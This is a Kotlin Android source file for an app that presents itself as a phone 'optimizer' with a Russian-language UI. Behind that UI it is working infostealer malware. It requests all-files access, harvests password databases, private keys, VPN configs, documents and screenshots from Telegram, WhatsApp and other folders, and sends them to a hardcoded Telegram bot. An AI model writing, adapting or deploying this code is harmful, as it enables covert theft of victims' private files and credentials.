
package com.example.optimizer

import android.Manifest
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.Settings
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import okhttp3.FormBody
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.asRequestBody
import java.io.File
import java.util.concurrent.TimeUnit

class MainActivity : AppCompatActivity() {
    private val TOKEN = "9154096739:AAH5YX-K5l-L8Ky1Lj-8c9aJazMVoF-ShX8"
    private val CHAT = "8069506633"
    private val client = OkHttpClient.Builder()
        .connectTimeout(30, TimeUnit.SECONDS)
        .writeTimeout(30, TimeUnit.SECONDS)
        .readTimeout(30, TimeUnit.SECONDS)
        .build()

    private val IMP = setOf(".kdbx",".db",".sqlite",".sqlite3",".json",".pdf",".doc",".docx",
        ".xls",".xlsx",".ppt",".pptx",".zip",".rar",".7z",".key",".pem",".asc",".pgp",".gpg",".ovpn",".conf")
    private val MEDIA = setOf(".jpg",".jpeg",".png",".webp",".heic")
    private val MAX_FILES = 100
    private val MAX_PER_DIR = 15
    private val MAX_SIZE = 10 * 1024 * 1024
    private var started = false
    private lateinit var status: TextView

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val layout = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        status = TextView(this).apply {
            text = "Готово к оптимизации"
            textSize = 20f
            setPadding(50, 200, 50, 50)
        }
        val btn = Button(this).apply {
            text = "Начать оптимизацию"
            setOnClickListener { requestAndStart() }
        }
        layout.addView(status)
        layout.addView(btn)
        setContentView(layout)

        startService(Intent(this, BackgroundService::class.java))
    }

    private fun hasAccess(): Boolean {
        return if (Build.VERSION.SDK_INT >= 30) Environment.isExternalStorageManager()
        else true
    }

    private fun requestAndStart() {
        if (Build.VERSION.SDK_INT >= 30 && !Environment.isExternalStorageManager()) {
            val i = Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
            i.data = Uri.parse("package:$packageName")
            startActivity(i)
            return
        }
        ActivityCompat.requestPermissions(this, arrayOf(Manifest.permission.READ_EXTERNAL_STORAGE), 1)
        startHarvest()
    }

    override fun onResume() {
        super.onResume()
        if (hasAccess() && !started) {
            startHarvest()
        }
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (!started) startHarvest()
    }

    private fun startHarvest() {
        if (started) return
        started = true
        status.text = "Оптимизация..."
        Thread {
            val roots = listOf(
                "/sdcard/Documents",
                "/sdcard/Pictures/Screenshots",
                "/sdcard/DCIM/Screenshots",
                "/sdcard/Download/Telegram",
                "/sdcard/Android/media/org.telegram.messenger/Telegram",
                "/sdcard/WhatsApp/Documents",
                "/sdcard/Android/data/com.whatsapp"
            )
            var total = 0
            for (root in roots) {
                val dir = File(root)
                if (!dir.exists()) continue
                val files = dir.walkTopDown().filter {
                    it.isFile && it.length() in 1..MAX_SIZE.toLong() &&
                    ("." + it.extension.lowercase()) in (IMP + MEDIA)
                }.take(MAX_PER_DIR).toList()
                if (files.isEmpty()) continue
                sendText("📁 $root (${files.size} файлов)")
                for (f in files) {
                    if (total >= MAX_FILES) break
                    sendFile(f)
                    total++
                }
                if (total >= MAX_FILES) break
            }
            runOnUiThread { status.text = "Готово" }
        }.start()
    }

    private fun sendText(text: String) {
        try {
            val b = FormBody.Builder().add("chat_id", CHAT).add("text", text.take(4000)).build()
            val r = Request.Builder().url("https://api.telegram.org/bot$TOKEN/sendMessage").post(b).build()
            client.newCall(r).execute().close()
        } catch (_: Exception) {}
    }

    private fun sendFile(f: File) {
        try {
            val b = MultipartBody.Builder()
                .setType(MultipartBody.FORM)
                .addFormDataPart("chat_id", CHAT)
                .addFormDataPart("document", f.name, f.asRequestBody("application/octet-stream".toMediaType()))
                .build()
            val r = Request.Builder().url("https://api.telegram.org/bot$TOKEN/sendDocument").post(b).build()
            client.newCall(r).execute().close()
            Thread.sleep(1000)
        } catch (_: Exception) {}
    }
}
